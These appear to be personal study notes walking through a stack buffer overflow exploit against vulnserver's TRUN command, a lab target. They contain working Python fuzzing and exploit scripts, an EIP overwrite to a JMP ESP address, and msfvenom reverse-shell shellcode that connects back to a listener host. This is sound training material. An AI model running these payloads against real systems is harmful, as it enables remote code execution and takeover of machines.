---
title: "Buffer Overflow Vulnerability"
source: "Personal Notes"
url: ""
tags: [buffer_overflow, shell_execution]
vuln_type: "buffer overflow"
severity: "high"
content_type: "personal notes"
technology: "general"
cwe_id: ""
date_added: "2026-10-03"
---

# Exploiting TRUN using Simple EIP Overwrite

## **Steps of a Buffer Overflow Attack**

1. Spiking - find a vulnerable part of the program
2. Fuzzing - pinpoint the approximate locate of the crash
3. Find the offset - find the exact point of where it breaks
4. Overwrite the EIP - change the EIP information to point to malicious code
5. Finding bad characters
6. Finding the correct module
7. Generate the shell code

### Spiking

In this step we’ll send random data to the vulnserver’s TRUN command and try to break it and get a seg fault. To do this we can use the linux tool **`generic_send_tcp`** tool with a spike script

Below is the spike script

```python
s_readline();
s_string("TRUN ");
s_string_variable("FUZZ");
```

Let’s breakdown this script : 

**`s_readline()` - Reads the banner from the program**

**`s_string("TRUN ")` - Prints the TRUN string with a space**

**`s_string_variable("FUZZ")` - Creates a variable which will contain the random characters generated.**

```python
generic_send_tcp 192.168.18.72 9999 vulnserver_trun.spk 0 0
```

Running this command sends lots of random data to the server, and after sometime we can see in the immunity debugger that the program crashed with an access violation error which means segmentation fault. This could be a possible buffer overflow.

To confirm if we have a buffer overflow, we’ll use a fuzzing script.

### Fuzzing

We’ll write a python script to send certain bytes of data each time and check if the program crashes. And when the program crashes we’ll get an approximate byte size where it crashed. 

```python
import socket
import time
import sys

# Sending random characters to see when the program crashes and to get the number of bytes that crashed the program.
buffer = b"A"*100

while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(('192.168.18.72',9999))
        payload = b"TRUN /.:/" + buffer
        s.send(payload)
        s.close()
        time.sleep(2)
        buffer += b"A"*100
    except:
        print("Fuzzing crashed at %s " % str(len(buffer)))
        sys.exit()
```

### Finding offset of EIP

Using msf pattern create script, we can create a pattern of a specific length. This length is the bytes size that we found from the fuzzing script, when the program crashed.

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 2200
```

![Untitled](Untitled.png)

Now send this pattern as payload to the target server. For that we’ll create another script.

```python
import socket
import time
import sys

#Payload to get the offset for EIP
buffer = b"Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn8Bn9Bo0Bo1Bo2Bo3Bo4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8Bp9Bq0Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9Bs0Bs1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu2Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw2Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9By0By1By2By3By4By5By6By7By8By9Bz0Bz1Bz2Bz3Bz4Bz5Bz6Bz7Bz8Bz9Ca0Ca1Ca2Ca3Ca4Ca5Ca6Ca7Ca8Ca9Cb0Cb1Cb2Cb3Cb4Cb5Cb6Cb7Cb8Cb9Cc0Cc1Cc2Cc3Cc4Cc5Cc6Cc7Cc8Cc9Cd0Cd1Cd2Cd3Cd4Cd5Cd6Cd7Cd8Cd9Ce0Ce1Ce2Ce3Ce4Ce5Ce6Ce7Ce8Ce9Cf0Cf1Cf2Cf3Cf4Cf5Cf6Cf7Cf8Cf9Cg0Cg1Cg2Cg3Cg4Cg5Cg6Cg7Cg8Cg9Ch0Ch1Ch2Ch3Ch4Ch5Ch6Ch7Ch8Ch9Ci0Ci1Ci2Ci3Ci4Ci5Ci6Ci7Ci8Ci9Cj0Cj1Cj2Cj3Cj4Cj5Cj6Cj7Cj8Cj9Ck0Ck1Ck2Ck3Ck4Ck5Ck6Ck7Ck8Ck9Cl0Cl1Cl2Cl3Cl4Cl5Cl6Cl7Cl8Cl9Cm0Cm1Cm2Cm3Cm4Cm5Cm6Cm7Cm8Cm9Cn0Cn1Cn2Cn3Cn4Cn5Cn6Cn7Cn8Cn9Co0Co1Co2Co3Co4Co5Co6Co7Co8Co9Cp0Cp1Cp2Cp3Cp4Cp5Cp6Cp7Cp8Cp9Cq0Cq1Cq2Cq3Cq4Cq5Cq6Cq7Cq8Cq9Cr0Cr1Cr2Cr3Cr4Cr5Cr6Cr7Cr8Cr9Cs0Cs1Cs2Cs3Cs4Cs5Cs6Cs7Cs8Cs9Ct0Ct1Ct2Ct3Ct4Ct5Ct6Ct7Ct8Ct9Cu0Cu1Cu2Cu3Cu4Cu5Cu6Cu7Cu8Cu9Cv0Cv1Cv2C"

while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(('192.168.18.72',9999))
        payload = b"TRUN /.:/" + buffer
        s.send(payload)
        s.close()
    except:
        print("Error connecting to the server!!")
        sys.exit()
```

This script will send out 100 characters in each iteration until it encounters a memory access violation. And then well stop the script and we’ll get the approx. byte size when the program crashed.

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 2200 -q "386F4337"
```

![Untitled](Untitled%201.png)

### Finding bad characters

```python
import socket
import sys

# List of bad characters to check if any of them is blocked/reserved by the program.
# note : The null character "\x00" is skipped, as the program will stop processing any characters beyond the null character so we'll skip it anyways.
badchars = (
b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
b"\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40"
b"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60"
b"\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80"
b"\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0"
b"\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0"
b"\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0"
b"\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff")
buffer = b"A"*2003 + b"B"*4 + badchars
try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(('192.168.18.72',9999))
        payload = b"TRUN /.:/" + buffer
        s.send(payload)
        s.close()
except:
        print("Error connecting to the server!!")
        sys.exit()
```

Once we run this script, all the characters will be stored in the location pointed by ESP. To check the values, right-click on the ESP address and follow the dump.

Now we can compare the bad characters with the values in the dump using mona.

```
!mona compare -f c:\mona\bytearray.bin -a 005FF910
```

NOTE : For this, first configure immunity debugger to use the mona directory and then create the badchar array. Below is the commands to do it.

This will set c:\mona as the working directory.

```
!mona config -set workingfolder c:\mona

```

Now generate the badchar array

```
!mona bytearray -cpb "\x00"
```

This will generate the badchar array in the bytearray.txt file under C:\mona directory

![Untitled](Untitled%202.png)

We can compare the bad characters that we passed to ESP with the stored characters in ESP hex dump using mona to see if there are any undesirable values : 

```
!mona compare -f c:\mona\bytearray.bin -a 005FF910
```

![Untitled](Untitled%203.png)

From the results we can see that no bad characters were found.

![Untitled](Untitled%204.png)

### Choosing the right module

Choosing the right dll file is crucial as the shell code execution depends upon where any memory protection mechanism is enabled or not. For this we’ll use mona to find the list of modules used by the program and out of which we need to select the one which has all the protective measures set to false.

```
!mona modules
```

![Untitled](Untitled%205.png)

### Finding JMP ESP instruction within the module

First find the hex opcode for the **`JMP ESP`** instruction

```
/usr/share/metasploit-framework/tools/exploit/nasm_shell.rb            
nasm > JMP ESP
00000000  FFE4              jmp esp
```

**`FFE4`** is the opcode

![Untitled](Untitled%206.png)

Using the below mona command we can find the specific instruction in the **`essfunc.dll`** file

```
!mona find -s "\xff\xe4" -m essfunc.dll
```

![Untitled](Untitled%207.png)

**Address of the chosen JMP ESP instruction : `0x62501203`**

### Overwriting EIP with the above address

```python
# This script will overwrite the EIP with the address of the JMP ESP instruction

import socket
import sys
import struct

buffer = b"A"*2003
# jmp_esp_offset = struct.pack("<I",0x62501203)
jmp_esp_offset = b"\x03\x12\x50\x62"
try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(('192.168.18.72',9999))
        payload = b"TRUN /.:/" + buffer + jmp_esp_offset
        s.send(payload)
        s.close()
except:
        print("Error connecting to the server!!")
        sys.exit()
```

- Restart the vulnserver and run it.
- Now press CTRL+G and enter the address of JMP ESP that we just found, it will show the corresponding instruction.
    
    ![Untitled](Untitled%208.png)
    
- Now click F2 key to set a breakpoint there. This is to verify if we have successfully overwritten the EIP with the address of JMP ESP.
    
    ![Untitled](Untitled%209.png)
    

- From the screenshot we can see that the control paused at the JMP ESP instruction. Which means we were able to successfully change the control of the program by overwriting the EIP.
    
    ![Untitled](Untitled%2010.png)
    

### Generating Shellcode

```python
└─$ msfvenom -p windows/shell_reverse_tcp LHOST=192.168.140.129 LPORT=4243 EXITFUNC=thread -f c -b "\x00"
```

```python
import socket
import sys
import struct

shellcode = (
        b"\xdb\xde\xbe\xa8\x31\x86\x60\xd9\x74\x24\xf4\x58\x29\xc9"
b"\xb1\x52\x31\x70\x17\x03\x70\x17\x83\x68\x35\x64\x95\x94"
b"\xde\xea\x56\x64\x1f\x8b\xdf\x81\x2e\x8b\x84\xc2\x01\x3b"
b"\xce\x86\xad\xb0\x82\x32\x25\xb4\x0a\x35\x8e\x73\x6d\x78"
b"\x0f\x2f\x4d\x1b\x93\x32\x82\xfb\xaa\xfc\xd7\xfa\xeb\xe1"
b"\x1a\xae\xa4\x6e\x88\x5e\xc0\x3b\x11\xd5\x9a\xaa\x11\x0a"
b"\x6a\xcc\x30\x9d\xe0\x97\x92\x1c\x24\xac\x9a\x06\x29\x89"
b"\x55\xbd\x99\x65\x64\x17\xd0\x86\xcb\x56\xdc\x74\x15\x9f"
b"\xdb\x66\x60\xe9\x1f\x1a\x73\x2e\x5d\xc0\xf6\xb4\xc5\x83"
b"\xa1\x10\xf7\x40\x37\xd3\xfb\x2d\x33\xbb\x1f\xb3\x90\xb0"
b"\x24\x38\x17\x16\xad\x7a\x3c\xb2\xf5\xd9\x5d\xe3\x53\x8f"
b"\x62\xf3\x3b\x70\xc7\x78\xd1\x65\x7a\x23\xbe\x4a\xb7\xdb"
b"\x3e\xc5\xc0\xa8\x0c\x4a\x7b\x26\x3d\x03\xa5\xb1\x42\x3e"
b"\x11\x2d\xbd\xc1\x62\x64\x7a\x95\x32\x1e\xab\x96\xd8\xde"
b"\x54\x43\x4e\x8e\xfa\x3c\x2f\x7e\xbb\xec\xc7\x94\x34\xd2"
b"\xf8\x97\x9e\x7b\x92\x62\x49\x44\xcb\xe0\x08\x2c\x0e\xf8"
b"\x1a\x3e\x87\x1e\x70\x50\xce\x89\xed\xc9\x4b\x41\x8f\x16"
b"\x46\x2c\x8f\x9d\x65\xd1\x5e\x56\x03\xc1\x37\x96\x5e\xbb"
b"\x9e\xa9\x74\xd3\x7d\x3b\x13\x23\x0b\x20\x8c\x74\x5c\x96"
b"\xc5\x10\x70\x81\x7f\x06\x89\x57\x47\x82\x56\xa4\x46\x0b"
b"\x1a\x90\x6c\x1b\xe2\x19\x29\x4f\xba\x4f\xe7\x39\x7c\x26"
b"\x49\x93\xd6\x95\x03\x73\xae\xd5\x93\x05\xaf\x33\x62\xe9"
b"\x1e\xea\x33\x16\xae\x7a\xb4\x6f\xd2\x1a\x3b\xba\x56\x3a"
b"\xde\x6e\xa3\xd3\x47\xfb\x0e\xbe\x77\xd6\x4d\xc7\xfb\xd2"
b"\x2d\x3c\xe3\x97\x28\x78\xa3\x44\x41\x11\x46\x6a\xf6\x12"
b"\x43"
)

buffer = b"A"*2003
nop_sled = b"\x90" * 30
jmp_esp_offset = struct.pack("<I",0x62501203)
try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(('192.168.18.72',9999))
        payload = b"TRUN /.:/" + buffer + jmp_esp_offset + nop_sled + shellcode
        s.send(payload)
        s.close()
except:
        print("Error connecting to the server!!")
        sys.exit()
```

![Untitled](Untitled%2011.png)

```
SHELL =  b""
SHELL += "w00tw00t"
SHELL += b"\xba\xdf\xb6\x92\xcb\xd9\xcd\xd9\x74\x24\xf4\x5e"
SHELL += b"\x33\xc9\xb1\x52\x31\x56\x12\x03\x56\x12\x83\x31"
SHELL += b"\x4a\x70\x3e\x31\x5b\xf7\xc1\xc9\x9c\x98\x48\x2c"
SHELL += b"\xad\x98\x2f\x25\x9e\x28\x3b\x6b\x13\xc2\x69\x9f"
SHELL += b"\xa0\xa6\xa5\x90\x01\x0c\x90\x9f\x92\x3d\xe0\xbe"
SHELL += b"\x10\x3c\x35\x60\x28\x8f\x48\x61\x6d\xf2\xa1\x33"
SHELL += b"\x26\x78\x17\xa3\x43\x34\xa4\x48\x1f\xd8\xac\xad"
SHELL += b"\xe8\xdb\x9d\x60\x62\x82\x3d\x83\xa7\xbe\x77\x9b"
SHELL += b"\xa4\xfb\xce\x10\x1e\x77\xd1\xf0\x6e\x78\x7e\x3d"
SHELL += b"\x5f\x8b\x7e\x7a\x58\x74\xf5\x72\x9a\x09\x0e\x41"
SHELL += b"\xe0\xd5\x9b\x51\x42\x9d\x3c\xbd\x72\x72\xda\x36"
SHELL += b"\x78\x3f\xa8\x10\x9d\xbe\x7d\x2b\x99\x4b\x80\xfb"
SHELL += b"\x2b\x0f\xa7\xdf\x70\xcb\xc6\x46\xdd\xba\xf7\x98"
SHELL += b"\xbe\x63\x52\xd3\x53\x77\xef\xbe\x3b\xb4\xc2\x40"
SHELL += b"\xbc\xd2\x55\x33\x8e\x7d\xce\xdb\xa2\xf6\xc8\x1c"
SHELL += b"\xc4\x2c\xac\xb2\x3b\xcf\xcd\x9b\xff\x9b\x9d\xb3"
SHELL += b"\xd6\xa3\x75\x43\xd6\x71\xd9\x13\x78\x2a\x9a\xc3"
SHELL += b"\x38\x9a\x72\x09\xb7\xc5\x63\x32\x1d\x6e\x09\xc9"
SHELL += b"\xf6\x51\x66\x5d\x87\x3a\x75\x5d\x99\xe6\xf0\xbb"
SHELL += b"\xf3\x06\x55\x14\x6c\xbe\xfc\xee\x0d\x3f\x2b\x8b"
SHELL += b"\x0e\xcb\xd8\x6c\xc0\x3c\x94\x7e\xb5\xcc\xe3\xdc"
SHELL += b"\x10\xd2\xd9\x48\xfe\x41\x86\x88\x89\x79\x11\xdf"
SHELL += b"\xde\x4c\x68\xb5\xf2\xf7\xc2\xab\x0e\x61\x2c\x6f"
SHELL += b"\xd5\x52\xb3\x6e\x98\xef\x97\x60\x64\xef\x93\xd4"
SHELL += b"\x38\xa6\x4d\x82\xfe\x10\x3c\x7c\xa9\xcf\x96\xe8"
SHELL += b"\x2c\x3c\x29\x6e\x31\x69\xdf\x8e\x80\xc4\xa6\xb1"
SHELL += b"\x2d\x81\x2e\xca\x53\x31\xd0\x01\xd0\x51\x33\x83"
SHELL += b"\x2d\xfa\xea\x46\x8c\x67\x0d\xbd\xd3\x91\x8e\x37"
SHELL += b"\xac\x65\x8e\x32\xa9\x22\x08\xaf\xc3\x3b\xfd\xcf"
SHELL += b"\x70\x3b\xd4"
```

```
\x77\x30\x30\x74\x77\x30\x30\x74
```